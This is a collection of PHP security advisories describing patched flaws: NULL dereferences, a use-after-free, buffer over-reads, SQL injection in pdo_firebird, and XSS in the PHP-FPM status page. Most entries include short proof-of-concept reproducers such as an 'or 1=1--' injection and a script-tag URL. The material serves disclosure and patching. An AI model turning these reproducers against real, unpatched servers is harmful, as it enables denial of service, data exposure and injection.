- Affected /: vulnerable < 8.3.29 patched 8.3.29
- Affected /: vulnerable < 8.4.16 patched 8.4.16
- Affected /: vulnerable < 8.5.1 patched 8.5.1

**Product:** PHP
**Version:** 8.5.0-DEV (CLI)
**CWE-ID:** CWE-476: NULL Pointer Dereference
**CVSS vector v.4.0:** 8.2 (AV:N/AC:H/AT:P/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N)
**Description:** A NULL pointer dereference occurs when the application dereferences a pointer that it expects to be valid, but is NULL, typically causing a crash or exit.
**Exploitation conditions:** An unauthorized user
**Mitigation:** Explicitly check whether a NULL pointer exists before dereferencing it.
**Researcher:** Aleksey Solovev (Positive Technologies)

## Research

The vulnerable source code is the `ZSTR_LEN(plc->quoted)` macro call in the `pdo_parse_params` function in `php-src/ext/pdo/pdo_sql_parser.re`. Inside the `ZSTR_LEN(plc->quoted)` macro, the `len` field is accessed.

_Figure 1. The `ZSTR_LEN` macro_
<img width="700" height="250" alt="image" src="https://github.com/user-attachments/assets/7f78a226-b0d2-4794-8b7c-4dd94e54fddc" />


However, when using a special character sequence, `plc->quoted` is equal to `0x0`.

_Figure 2. The vulnerable source code_
<img width="975" height="568" alt="image" src="https://github.com/user-attachments/assets/e141b565-6408-4e13-9bfe-e6308c17d154" />

The `plc->quoted` field is generated in this case on line 302 when calling the `stmt->dbh->methods->quoter` function.

_Figure 3. `plc->quoted` initialization_
<img width="975" height="246" alt="image" src="https://github.com/user-attachments/assets/60a42bdc-c951-494f-b05b-ff98bab7c6f5" />

When calling `stmt->dbh->methods->quoter`, the quoting function `pgsql_handle_quoter` for PG will be called. On line 407, it will call the PG library function `PQescapeStringConn`, which will return an error when processing the special sequence, returning NULL as a result. This result will be assigned to the `plc->quoted` field.

_Figure 4. Returning NULL when error occurs_
<img width="975" height="318" alt="image" src="https://github.com/user-attachments/assets/01b4b7c4-ec38-41cb-a2c9-da60a855d56a" />

## Vulnerability reproduction

The PHP language was compiled using the following commands.

_Listing 1. Compiling PHP_
```
$ git clone https://github.com/php/php-src.git
$ cd php-src
$ ./buildconf
$ ./configure CFLAGS="-fsanitize=address -g" CXXFLAGS="-fsanitize=address -g" 
LDFLAGS="-fsanitize=address" --with-pdo-pgsql --enable-debug
$ make -j8
$ ./sapi/cli/php -v
PHP 8.5.0-dev (cli) (built: Sep 22 2025 13:24:35) (NTS DEBUG)
Copyright (c) The PHP Group
Zend Engine v4.5.0-dev, Copyright (c) Zend Technologies
    with Zend OPcache v8.5.0-dev, Copyright (c), by Zend Technologies
```

Next, the following PHP code was placed on the server, causing to `Segmentation fault`.
Enabling the `PDO::ATTR_EMULATE_PREPARES` mode is the key element of this code. 
The problem is caused by a non-existent sequence of characters in hexadecimal notation, for example `\x99`.

_Listing 2. Source code on the server_
```
<?php
    ini_set('memory_limit', '-1');

    $dsn        = "pgsql:host=localhost;port=5432;dbname=db";
    $username   = 'manager';
    $password   = 'password';

    try {
        $pdo = new PDO($dsn, $username, $password, [
            PDO::ATTR_EMULATE_PREPARES => true
        ]);

        $sql = "SELECT * FROM users where username = :username";
        $stmt = $pdo->prepare($sql);
        
        $p1 = "alice\x99";
        $stmt->execute(['username' => $p1]);

        foreach ($stmt as $row) {
            print_r($row);
        }
    } catch (PDOException $e) { echo $e->getMessage(); }
?>

```

Executing the following PHP code results in `Segmentation fault`, which leads to Denial of Service (DoS).

_Figure 5. Demonstration of the vulnerability_
<img width="975" height="875" alt="image" src="https://github.com/user-attachments/assets/e928ad2c-6355-44a0-bd70-f2a2d84da76c" />

## Security impact

If there is no extra validaiton for zero byte of the quoted user input, then it could lead to a potential DoS and for ZTS mode stopping all other currently served requests in the process.

## Credits
Aleksey Solovev (Positive Technologies)


## GHSA-www2-q4fc-65wf — Null byte termination in dns_get_record()
- CVE: None | Severity: low | CVSS: None `None` | CWE: 
- Published: 2025-12-18T16:11:09Z | URL: https://github.com/php/php-src/security/advisories/GHSA-www2-q4fc-65wf
- Affected /: vulnerable < 8.1.34 patched 8.1.34
- Affected /: vulnerable < 8.2.30 patched 8.2.30
- Affected /: vulnerable < 8.3.29 patched 8.3.29
- Affected /: vulnerable < 8.4.16 patched 8.4.16
- Affected /: vulnerable < 8.5.1 patched 8.5.1
- Credits: mdsnins

### Summary

As GHSA-3cr5-j632-f35r, same null termination is occuring

### Details

dns_get_record() and other DNS functions don't have any null contain check, leads potential SSRF or unexpected behavior.

### PoC

```php
<?php

var_dump(dns_get_record("php.net\0aa"));
```

Result: DNS records of `php.net`
Expect: Fails to call

### Security impact

(Even though it's too low but,) Probability of SSRF


## GHSA-4jhr-8w89-j733 — DoS attack via DOMNode::C14N()
- CVE: CVE-2026-7263 | Severity: high | CVSS: None `None` | CWE: CWE-404
- Published: 2026-05-07T12:54:39Z | URL: https://github.com/php/php-src/security/advisories/GHSA-4jhr-8w89-j733
- Affected php/ext-dom: vulnerable < 8.4.21 patched 8.4.21
- Affected php/ext-dom: vulnerable < 8.5.6 patched 8.5.6
- Credits: iluuu1994

**Researcher: Nikita Sveshnikov (Positive Technologies)**

In `DOMNode::C14N()`, improper removal of a `xmlns` libxml2 attribute from a doubly linked list can lead to a corrupt, circular linked list. The linked list is iterated in many places in PHP and libxml2, leading to DoS through segfaults, or temporal and spatial resource starvation.

```php
$doc = Dom\HTMLDocument::createFromString('<svg foo="foo" xmlns="" bar="bar">');
$doc->C14N();
// Segfault on cleanup

// Or

$doc = Dom\HTMLDocument::createFromString('<svg foo="foo" xmlns="" bar="bar">');
$doc->C14N();
$svg = $doc->documentElement->childNodes[1]->childNodes[0];
foreach ($svg->attributes as $prop) {} // This will loop forever
```

The attribute is removed incorrectly here:

https://github.com/php/php-src/blob/f0f28b763c8696511c3b80fb8b25ae8765b2d94b/ext/dom/node.c#L2134-L2141

Notice the `attr->prev = attr->next;` instead of `attr->prev->next = attr->next;`. The attribute is later (correctly) restored here:

https://github.com/php/php-src/blob/f0f28b763c8696511c3b80fb8b25ae8765b2d94b/ext/dom/node.c#L2182-L2189

After both procedures, the following graph:

```mermaid
flowchart TD
    A -- "Next" --> xmlns
    xmlns -- "Prev" --> A
    xmlns -- "Next" --> B
    B -- "Prev" --> xmlns
```

Would result in this graph:

```mermaid
flowchart TD
    A -- "Next" --> xmlns
    xmlns -- "Prev" --> B
    xmlns -- "Next" --> B
    B -- "Prev" --> xmlns
    B -- "Next" --> xmlns
```

Continuously following `next` will result in an infinite loop.

## GHSA-96wq-48vp-hh57 — Signed integer overflow in metaphone()
- CVE: CVE-2026-7568 | Severity: low | CVSS: None `None` | CWE: CWE-125, CWE-190
- Published: 2026-05-07T12:54:56Z | URL: https://github.com/php/php-src/security/advisories/GHSA-96wq-48vp-hh57
- Affected php/ext-standard: vulnerable < 8.2.31 patched 8.2.31
- Affected php/ext-standard: vulnerable < 8.3.31 patched 8.3.31
- Affected php/ext-standard: vulnerable < 8.4.21 patched 8.4.21
- Affected php/ext-standard: vulnerable < 8.5.6 patched 8.5.6
- Credits: TimWolla

**Researcher: Aleksey Solovev (Positive Technologies)**

The PHP standard library provides the function `metaphone()` (php-src/ext/standard/metaphone.c). This function is used for searching and matching words based on their phonetic sound.

This function declares the variable `signed int w_idx`, keeping track of the current position into the string passed to `metaphone()`.

https://github.com/php/php-src/blob/9498bc3ee131616344370f59d4f1a6bb46375750/ext/standard/metaphone.c#L171

The maximum value the `signed int` type can hold is (usually) `2_147_483_647`. In C, exceeding this value for signed types is undefined behavior. Frequently, the value will wrap around and result in the value `-2_147_483_648`, but this behavior is not guaranteed.

If the string passed to `metaphone()` has a length of `>2_147_483_647`, a signed integer overflow can occur, resulting in undefined behavior. Accessing the current word after an overflow can result in a segmentation fault or access unrelated memory.

```php
<?php

ini_set('memory_limit', '-1');
$str = str_repeat('0', 2 * (1024 ** 3) - 2) . 'AE';
metaphone($str, 1);

?>
```

```
$ ./php cli.php
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2977930==ERROR: AddressSanitizer: SEGV on unknown address 0x74748ba00018 (pc 0x6051a40f8a68 bp 0x7ffca9b12420 sp 0x7ffca9b123d0 T0)
==2977930==The signal is caused by a READ memory access.
    #0 0x6051a40f8a68 in metaphone /home/administrator/php/php-src/ext/standard/metaphone.c:192
    #1 0x6051a40f8433 in zif_metaphone /home/administrator/php/php-src/ext/standard/metaphone.c:43
    #2 0x6051a4552725 in ZEND_DO_ICALL_SPEC_RETVAL_UNUSED_HANDLER /home/administrator/php/php-src/Zend/zend_vm_execute.h:1355
    #3 0x6051a46b7f4a in execute_ex /home/administrator/php/php-src/Zend/zend_vm_execute.h:116436
    #4 0x6051a46cd123 in zend_execute /home/administrator/php/php-src/Zend/zend_vm_execute.h:121924
    #5 0x6051a4831146 in zend_execute_script /home/administrator/php/php-src/Zend/zend.c:1981
    #6 0x6051a42653ef in php_execute_script_ex /home/administrator/php/php-src/main/main.c:2645
    #7 0x6051a42657ff in php_execute_script /home/administrator/php/php-src/main/main.c:2685
    #8 0x6051a4836cb6 in do_cli /home/administrator/php/php-src/sapi/cli/php_cli.c:951
    #9 0x6051a4839283 in main /home/administrator/php/php-src/sapi/cli/php_cli.c:1362
    #10 0x74758f42a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #11 0x74758f42a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #12 0x6051a3406d04 in _start (/home/administrator/php/php-src/sapi/cli/php+0x606d04) (BuildId: 675b273c6c01d12f08faaf607fb51c198e4db43b)

AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /home/administrator/php/php-src/ext/standard/metaphone.c:192 in metaphone
==2977930==ABORTING
```

## GHSA-w476-322c-wpvm — SQL injection in pdo_firebird via NUL bytes in quoted strings
- CVE: CVE-2025-14179 | Severity: high | CVSS: None `None` | CWE: CWE-89
- Published: 2026-05-07T12:55:05Z | URL: https://github.com/php/php-src/security/advisories/GHSA-w476-322c-wpvm
- Affected php/ext-pdo_firebird: vulnerable < 8.2.31 patched 8.2.31
- Affected php/ext-pdo_firebird: vulnerable < 8.3.31 patched 8.3.31
- Affected php/ext-pdo_firebird: vulnerable < 8.4.21 patched 8.4.21
- Affected php/ext-pdo_firebird: vulnerable < 8.5.6 patched 8.5.6
- Credits: iluuu1994, arnaud-lb

Improper handling of NUL bytes during the preparation of Firebird SQL queries leads to sections of the of the query being dropped. NUL bytes can find their way into queries even under regular circumstances via `PDO::quote()`.

https://github.com/php/php-src/blob/046ffa257581d6f1a709e9fbc4638793c2ac7e22/ext/pdo_firebird/firebird_driver.c#L437-L442

A new query is constructed token-by-token. In the case of a `ttString` `'\0'`, the string is copied via `strncat()` rather than `memcpy()`, stopping after the first `'` quote and ignoring both the `\0` and terminating `'` quote. This will incorrectly embed the SQL tokens following the string into the string, allowing for trivial SQL injection if the next string is also attacker-controlled.

```php
$dbh->exec('CREATE TABLE users (name VARCHAR(255))');
$dbh->exec("INSERT INTO users VALUES ('Foo')");
$dbh->exec("INSERT INTO users VALUES ('Bar')");

$param = $dbh->quote("\0");
$param2 = $dbh->quote('or 1=1--');

$stmt = $dbh->query("SELECT * FROM users WHERE name = {$param} AND name = {$param2}");

// Before preparation:
// SELECT * FROM users WHERE name = '\0' AND name = 'or 1=1--'

// After preparation:
// SELECT * FROM users WHERE name = ' AND name = 'or 1=1--'

echo json_encode($stmt->fetchAll(PDO::FETCH_ASSOC)) . "\n";
// [{"NAME":"Foo"},{"NAME":"Bar"}]
```

This incorrect preparation applies to `SELECT`, `INSERT`, `UPDATE`, `DELETE`, `MERGE`, `WITH` and `EXECUTE` statements.

## Credits
Aleksey Solovev, Nikita Sveshnikov (Positive Technologies)

## GHSA-74r9-qxhc-fx53 — Global buffer over-read in mb_convert_encoding() with attacker-supplied encoding
- CVE: CVE-2026-6104 | Severity: medium | CVSS: None `None` | CWE: CWE-125
- Published: 2026-05-07T12:55:25Z | URL: https://github.com/php/php-src/security/advisories/GHSA-74r9-qxhc-fx53
- Affected php/ext-mbstring: vulnerable < 8.4.21 patched 8.4.21
- Affected php/ext-mbstring: vulnerable < 8.5.6 patched 8.5.6
- Credits: AkshayJainG, iluuu1994

## Summary

A global buffer over-read exists in `mbfl_name2encoding_ex()` (`ext/mbstring/libmbfl/mbfl/mbfl_encoding.c`, line 352), called from `mb_convert_encoding(...)` and other mbstring functions, when parsing encoding names with embedded NUL bytes.

## Root Cause

In `mbfl_name2encoding_ex`, the MIME name search loop (line 352) uses:

```c
if (strncasecmp((*encoding)->mime_name, name, name_len) == 0 && (*encoding)->mime_name[name_len] == '\0') {
```

When `name` contains an embedded NUL byte (e.g., `"UTF-8\x00AAAA..."`), `strncasecmp` returns 0 after matching up to the NUL (since both strings have NUL at the same position). The subsequent check `(*encoding)->mime_name[name_len]` then reads at offset `name_len` (e.g., 22) from `mime_name`, which is only 6 bytes long (`"UTF-8\0"`). This reads 16+ bytes past the end of the global string into adjacent global memory.

The same issue exists on lines 362 for encoding aliases.

## Minimal Reproducer

```php
<?php
$encoding = "UTF-8\x00AAAAAAAAAAAAAAAA";
mb_convert_encoding('foo', $encoding, $encoding)
```

Running with ASan-instrumented PHP 8.4.20:

```
==552769==ERROR: AddressSanitizer: global-buffer-overflow on address 0x...
READ of size 1
    #0 in mbfl_name2encoding_ex mbfl_encoding.c:352
    #1 in php_mb_parse_encoding_list mbstring.c:350
    #2 in zif_mb_convert_encoding mbstring.c:2865
```

## Attack Surface

- Triggerable when a attacker-controlled encoding is passed to `mb_convert_encoding()` without sanitization
- Also affected are `mb_detect_encoding()`, `mb_convert_variables()`, `mb_detect_order()`, as well as the `mbstring.detect_order` and `mbstring.http_output` INI settings.
- Out-of-bounds read of global memory (CWE-125)
- Information disclosure of adjacent global data; not directly exploitable for code execution

## Environment

- PHP 8.4.0+, `-fsanitize=address,undefined`

## GHSA-m8rr-4c36-8gq4 — Out-of-bounds read in urldecode()
- CVE: CVE-2026-7258 | Severity: medium | CVSS: None `None` | CWE: CWE-125
- Published: 2026-05-07T12:56:13Z | URL: https://github.com/php/php-src/security/advisories/GHSA-m8rr-4c36-8gq4
- Affected php/php-src: vulnerable < 8.2.31 patched 8.2.31
- Affected php/php-src: vulnerable < 8.3.31 patched 8.3.31
- Affected php/php-src: vulnerable < 8.4.21 patched 8.4.21
- Affected php/php-src: vulnerable < 8.5.6 patched 8.5.6
- Credits: xfourj, iluuu1994

Consider the following snippet within `php_url_decode_ex()` at `ext/standard/url.c`, called from PHPs `urldecode()` function:

https://github.com/php/php-src/blob/dcf653339c245e25ea319248d0fc071a9405d688/ext/standard/url.c#L592-L593

According to the C11 specification, `isxdigit()`'s (and all other `ctype.h` functions') only argument is of type `int`, and any value passed to it must be representable by `unsigned char`, i.e. 0-255.

§7.4:

> The header <ctype.h> declares several functions useful for classifying and mapping characters. In all cases the argument is an int, the value of which shall be representable as an unsigned char or shall equal the value of the macro EOF. If the argument has any other value, the behavior is undefined.

On platforms where plain `char` is signed (which is most), passing a `char` with a value <0 to `int` (or casting to `int` explicitly as in this case) will lead to signed integer extension, leading to a negative `int` value. Instead, the `char` value should be cast to `unsigned char`, so that no sign extension occurs.

Most platforms account for this common mistake. However, on NetBSD passing negative values to `isxdigit()` lead to an out-of-bounds read, leading to a segfault.

```php
urldecode("%\x80");
```

## GHSA-85c2-q967-79q5 — Use-After-Free in SOAP using Apache map with Remote Code Execution
- CVE: CVE-2026-6722 | Severity: high | CVSS: None `None` | CWE: CWE-416
- Published: 2026-05-07T12:56:25Z | URL: https://github.com/php/php-src/security/advisories/GHSA-85c2-q967-79q5
- Affected php/ext-soap: vulnerable < 8.2.31 patched 8.2.31
- Affected php/ext-soap: vulnerable < 8.3.31 patched 8.3.31
- Affected php/ext-soap: vulnerable < 8.4.21 patched 8.4.21
- Affected php/ext-soap: vulnerable < 8.5.6 patched 8.5.6
- Credits: brettgervasoni, iluuu1994, ndossche

ext-soap supports deduplicating objects in the XML graph through `id` and `href`. When traversing the XML graph, ext-soap will remember all plain PHP objects using the hash map `SOAP_GLOBAL(ref_map)`, where the pointer to the libxml2 node acts as a key, and the PHP object as a value. This happens in `soap_add_xml_ref()`.

https://github.com/php/php-src/blob/dcf653339c245e25ea319248d0fc071a9405d688/ext/soap/php_encoding.c#L349-L354

Crucially, the reference count of the PHP object is _not_ increased. Normally this is not a problem, as all objects in the XML graph are stored in the resulting object graph and cannot be freed.

`soap_check_xml_ref()` does the opposite of `soap_add_xml_ref()`; it will check whether some libxml2 node as already been evaluated and stored in `SOAP_GLOBAL(ref_map)`.

https://github.com/php/php-src/blob/dcf653339c245e25ea319248d0fc071a9405d688/ext/soap/php_encoding.c#L331-L347

The Apache map offers a mechanism to free objects between these two points by overwriting existing map entries.

```php
class Handler {
    public function test($map, $stale) {
        global $result;
        $result = $stale;
    }
}

$envelope = <<<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<soapenv:Envelope
    xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
    xmlns:xsd="http://www.w3.org/2001/XMLSchema">

    <soapenv:Body>
        <test>
            <map xsi:type="apache:Map" xmlns:apache="http://xml.apache.org/xml-soap">
                <item>
                    <key>somekey</key>
                    <value id="stale"><object>Stale</object></value>
                </item>
                <item>
                    <key>somekey</key>
                    <value></value>
                </item>
            </map>
            <stale href="#stale"/>
        </test>
    </soapenv:Body>
</soapenv:Envelope>
XML;

$s = new SoapServer(null, ['uri' => 'urn:a']);
$s->setClass(Handler::class);
$s->handle($envelope);
var_dump($result);
```

This example will:

- evaluate the `map` node
- evaluate the `Stale` object, which includes calling calling `soap_add_xml_ref()` to remember it in `SOAP_GLOBAL(ref_map)`
- add the resulting object to a temporary map, which will be the result of the Apache map node
- overwrite the object immediately with `NULL` for the `<item>` with an empty `<value>`, releasing the `Stale` object only strongly referenced by the temporary map, with the reference in `SOAP_GLOBAL(ref_map)` becoming stale
- have `<stale href="#stale"/>` refer to this stale pointer within `SOAP_GLOBAL(ref_map)`, reusing the freed memory

After this code, `$result` will refer to the stale memory where `Stale` was previously allocated. The attacker has high control over this memory segment by subsequently allocating plain strings, leading to Remote Code Execution.

The solution is straight forward, namely increase the reference count before adding objects to `SOAP_GLOBAL(ref_map)`, and configure a `ZVAL_PTR_DTOR` deallocator to release the objects when the procedure is done.

## GHSA-7qg2-v9fj-4mwv — XSS within PHP-FPM status endpoint
- CVE: CVE-2026-6735 | Severity: medium | CVSS: None `None` | CWE: CWE-79
- Published: 2026-05-07T12:56:51Z | URL: https://github.com/php/php-src/security/advisories/GHSA-7qg2-v9fj-4mwv
- Affected php/PHP-FPM: vulnerable < 8.2.31 patched 8.2.31
- Affected php/PHP-FPM: vulnerable < 8.3.31 patched 8.3.31
- Affected php/PHP-FPM: vulnerable < 8.4.21 patched 8.4.21
- Affected php/PHP-FPM: vulnerable < 8.5.6 patched 8.5.6
- Credits: llrolly, bukka

Improper sanitization of the request URI within the PHP-FPM status page allows an attacker to execute arbitrary JavaScript code (XSS) on the victims machine, possibly stealing cookies on insufficiently hardened systems, or stealing other sensitive data such as the information from the status page itself. An attacker does not require authentication or access to the `/status` endpoint in order to trigger XSS, but may simply visit a URI embedding the malicious code.

1. Navigate to `example.com/<script>alert()</script>`
2. Navigate to `example.com/status?full&html`
3. Observe the JavaScript pop-up.

The same is possible for the XML endpoint, possibly embedding malicious XML nodes into the status report.

1. Navigate to `example.com/<`
2. Navigate to `example.com/status?full&xml`
3. Observe the XML parsing error.

## GHSA-wm6j-2649-pv75 — Null pointer dereference in php_mb_check_encoding() via mb_ereg_search_init()
- CVE: CVE-2026-7259 | Severity: low | CVSS: None `None` | CWE: CWE-476
- Published: 2026-05-07T12:57:13Z | URL: https://github.com/php/php-src/security/advisories/GHSA-wm6j-2649-pv75
- Affected php/ext-mbstring: vulnerable < 8.5.6 patched 8.5.6
- Affected php/ext-mbstring: vulnerable < 8.4.21 patched 8.4.21
- Affected php/ext-mbstring: vulnerable < 8.3.31 patched 8.3.31
- Affected php/ext-mbstring: vulnerable < 8.2.31 patched 8.2.31
- Credits: vi3tL0u1s, iluuu1994

The following PHP code triggers a segmentation fault due to a NULL pointer dereference:

```php
<?php
mb_regex_encoding('iso-8859-11');
$test_str = 'x';

if (mb_ereg_search_init($test_str)) {
    $val = mb_ereg_search_pos("x");
    var_dump($val);
} else {
    var_dump(false);
}
```

The crash occurs due to a mismatch between Oniguruma and mbfl encoding support:

1. **Oniguruma** (the regex library) supports `iso-8859-11` (Thai encoding)
2. **mbfl** (mbstring's internal encoding library) does **NOT** support `iso-8859-11`

https://github.com/php/php-src/blob/0d9ff00394d9447992bb66ccb1cef3edf70576bd/ext/mbstring/php_mbregex.c#L404-L413

When `mb_regex_encoding('iso-8859-11')` is called:
- `php_mb_regex_set_mbctype()` validates the encoding against Oniguruma → **succeeds**
- `mbfl_name2encoding('iso-8859-11')` is called → returns **NULL**
- `MBREX(current_mbctype_mbfl_encoding)` is set to **NULL**

Later, when `mb_ereg_search_init()` calls `php_mb_check_encoding()`:
- `php_mb_regex_get_mbctype_encoding()` returns NULL
- `php_mb_check_encoding()` dereferences the `NULL` pointer → **SEGV**

This vulnerability allows a denial of service (DoS). An attacker can reliably crash a PHP process when user-controlled input influences the encoding passed to `mb_regex_encoding()` and the application subsequently uses mbregex search APIs.

Enumeration of all Oniguruma-supported encodings vs mbfl support:

| Encoding / aliases | Oniguruma | mbfl | Status |
|--------------------|-----------|------|--------|
| iso-8859-1 … iso-8859-10 | ✓ | ✓ | Safe |
| iso-8859-11, ISO8859-11 | ✓ | ✗ | **CRASH** |
| iso-8859-13 … iso-8859-16 | ✓ | ✓ | Safe |
| EUC-JP aliases: UJIS | ✓ | ✗ | **CRASH** |
| EUC-CN aliases: GB-2312 | ✓ | ✗ | **CRASH** |
| KOI8 aliases: KOI-8R | ✓ | ✗ | **CRASH** |
| ASCII aliases: US_ASCII, ISO646 | ✓ | ✗ | **CRASH** |
| KOI8 (no suffix) | ✓ | ✗ | Safe (rejected by mb_regex_encoding()) |
| All other encodings | ✓ | ✓ | Safe |

### Credits
Viet Hoang Luu - The University of Melbourne
Amirmohammad Pasdar - The University of Melbourne
Wachiraphan Charoenwet - The University of Melbourne
Shaanan Cohney - The University of Melbourne
Toby Murray - The University of Melbourne
Van-Thuan Pham - The University of Melbourne


## GHSA-m33r-qmcv-p97q — SoapServer session-persisted object use-after-free via SOAP header fault
- CVE: CVE-2026-7261 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2026-05-07T12:57:35Z | URL: https://github.com/php/php-src/security/advisories/GHSA-m33r-qmcv-p97q
- Affected php/ext-soap: vulnerable < 8.2.31 patched 8.2.31
- Affected php/ext-soap: vulnerable < 8.3.31 patched 8.3.31
- Affected php/ext-soap: vulnerable < 8.4.21 patched 8.4.21
- Affected php/ext-soap: vulnerable < 8.5.6 patched 8.5.6
- Credits: iliaal, iluuu1994

`SOAP_PERSISTENCE_SESSION` allows to persist the SOAP handler object between requests using the session storage. Normally the object is immediately released after `SoapServer::handle()`, unless this setting is specified. This differentiation happens with the `service->soap_class.persistence != SOAP_PERSISTENCE_SESSION` check. `soap.c` fails to account for this flag in two places: 

https://github.com/php/php-src/blob/0d9ff00394d9447992bb66ccb1cef3edf70576bd/ext/soap/soap.c#L1595

https://github.com/php/php-src/blob/0d9ff00394d9447992bb66ccb1cef3edf70576bd/ext/soap/soap.c#L1600

Both of them are failure cases when a handler function for a header node either returned `false` or threw an exception. When the session is written, the freed object will be read and written to the session storage, resulting in a use-after-free. Normally, a SOAP server will only handle one SOAP request per PHP request, so it's unlikely that the attacker will be able to control the freed memory segment, though it is not impossible.

The following example demonstrates the use-after-free.

```php
class SoapSrv {
    public function return()  {
        return new SoapFault('Server', 'denied');
    }
    public function hello() {
        return 'ok';
    }
}

session_start();

$srv = new SoapServer(null, ['uri' => 'urn:a']);
$srv->setClass('SoapSrv');
$srv->setPersistence(SOAP_PERSISTENCE_SESSION);

$srv->handle(<<<XML
<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:a="urn:a">
  <soap:Header>
    <a:return/>
  </soap:Header>
  <soap:Body>
    <a:hello/>
  </soap:Body>
</soap:Envelope>
XML);
```

## GHSA-hmxp-6pc4-f3vv — NULL pointer dereference in SOAP apache:Map decoder with missing <value>
- CVE: CVE-2026-7262 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2026-05-07T12:57:55Z | URL: https://github.com/php/php-src/security/advisories/GHSA-hmxp-6pc4-f3vv
- Affected php/ext-soap: vulnerable < 8.2.31 patched 8.2.31
- Affected php/ext-soap: vulnerable < 8.3.31 patched 8.3.31
- Affected php/ext-soap: vulnerable < 8.4.21 patched 8.4.21
- Affected php/ext-soap: vulnerable < 8.5.6 patched 8.5.6
- Credits: iliaal, iluuu1994

`to_zval_map()` in `ext/soap/php_encoding.c` decodes `apache:Map` nodes. The `<key>` branch correctly guards against missing keys, but the `<value>` branch rechecks `xmlKey` instead of `xmlValue`:

https://github.com/php/php-src/blob/0d9ff00394d9447992bb66ccb1cef3edf70576bd/ext/soap/php_encoding.c#L2780-L2788

In addition, `master_to_zval_int()` accesses `data->properties` without a `NULL` check, where `data` corresponds to the missing `<value>` node. This branch is reachable when `SOAP_GLOBAL(typemap)` is set, i.e. when the SOAP server has a typemap configured. By embedding an `apache:Map` node with a missing `<value>` node into the request, the process will segfault with a `NULL` pointer dereference violation. Under the described circumstances, DoS becomes trivial with the following example:

```php
$request = <<<XML
<?xml version="1.0" encoding="UTF-8"?>
<soap:Envelope
    xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
    xmlns:xsd="http://www.w3.org/2001/XMLSchema"
    xmlns:apache="http://xml.apache.org/xml-soap">
  <soap:Body>
    <test>
      <map xsi:type="apache:Map">
        <item><key>foo</key></item>
      </map>
    </test>
  </soap:Body>
</soap:Envelope>
XML;

$server = new SoapServer(null, [
    'uri' => 'urn:test',
    'typemap' => [['type_name' => 'anything']],
]);
$server->addFunction('test');
function test($m) {}
$server->handle($request);
```

## GHSA-7jrw-539f-x6vr — ext/openssl: Memory corruption (zend_mm_heap corrupted) in openssl_encrypt with AES-WRAP-PAD
- CVE: CVE-2026-14355 | Severity: medium | CVSS: 4.8 `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:L` | CWE: 
- Published: 2026-07-02T16:56:26Z | URL: https://github.com/php/php-src/security/advisories/GHSA-7jrw-539f-x6vr
- Affected /: vulnerable < 8.2.32 patched 8.2.32
- Affected /: vulnerable < 8.3.32 patched 8.3.32
- Affected /: vulnerable < 8.4.23 patched 8.4.23
- Affected php/: vulnerable < 8.5.8 patched 8.5.8

### Summary
Usate of AES-WRAP-PAD can result in memory corruption and abort of application. 

### Details

The output buffer for the AES key-wrap-with-padding operation is sized from the plaintext length without accounting for RFC 5649 expansion. Key-wrap-with-pad rounds the plaintext up to the next 8-byte boundary and prepends an 8-byte AIV, so ciphertext length is roundup(len, 8) + 8, not a function of the raw input length. The zend_string PHP allocates is therefore too small for what OpenSSL's EVP_EncryptUpdate/EVP_EncryptFinal writes.

OpenSSL writes the full wrapped output past the end of the undersized heap allocation, corrupting adjacent Zend MM heap metadata. This surfaces as the zend_mm_heap corrupted abort — the allocator detecting corrupted bookkeeping on a later operation, not at the moment of the overflow.

Further details in https://github.com/php/php-src/issues/22186 

### Impact

If the attacker is able to find implementation using this rarely used algorithm, it can potentially abort the application and possibly cause DoS for the application.

## GHSA-mhmq-mmqj-2v39 — Failure to setup TLS with a remote server can result in a remote DoS
- CVE: CVE-2026-12184 | Severity: high | CVSS: None `None` | CWE: 
- Published: 2026-07-02T17:01:28Z | URL: https://github.com/php/php-src/security/advisories/GHSA-mhmq-mmqj-2v39
- Affected /: vulnerable < 8.3.32 patched 8.3.32
- Affected /: vulnerable < 8.4.21 patched 8.4.21
- Affected /: vulnerable < 8.5.6 patched 8.5.6
- Credits: ndossche

### Summary

In `php_stream_url_wrap_http_ex`, when TLS crypto setup fails (via `php_stream_xport_crypto_setup` or `php_stream_xport_crypto_enable`), the stream is closed and reset to `NULL`.
However, the subsequent peer name cleanup block unconditionally tries to reset the peer name.
This is triggerable via a failure to validate the peer name or an expired certificate.

As demonstrated by https://github.com/php/php-src/issues/21468 this is triggerable without requiring specially-crafted code, and with a remote server.

### Details

Patch available via https://github.com/php/php-src/pull/21031

### Impact

The impact is a remotely-triggerable DoS bringing the entire fpm process down with all its workers.

### Additional Information

This was first discovered by a hybrid static-dynamic analyzer I'm developing.

## GHSA-7qpv-r5mr-78m4 — SQL injection in ext-pgsql via E'...' backslash breakout
- CVE: CVE-2026-17543 | Severity: high | CVSS: None `None` | CWE: CWE-89
- Published: 2026-07-30T11:02:39Z | URL: https://github.com/php/php-src/security/advisories/GHSA-7qpv-r5mr-78m4
- Affected php/ext-pgsql: vulnerable <8.2.33 patched 8.2.33
- Affected php/ext-pgsql: vulnerable <8.3.33 patched 8.3.33
- Affected php/ext-pgsql: vulnerable <8.4.24 patched 8.4.24
- Affected php/ext-pgsql: vulnerable <8.5.9 patched 8.5.9
- Credits: ExPatch-LLC, alexandre-daubois, iluuu1994, mbeccati

`php_pgsql_convert()` is used to convert and escape user-provided parameters in `pg_insert()`, `pg_update()`, `pg_select()`, and `pg_delete()`. It does so using `PQescapeStringConn()` and then wraps the result in an escape string constant, `E'...'` (via `php_pgsql_add_quotes()`).

https://github.com/php/php-src/blob/cbc0489126a7682796aad1e5fb4e51de74af162c/ext/pgsql/pgsql.c#L4751-L4757

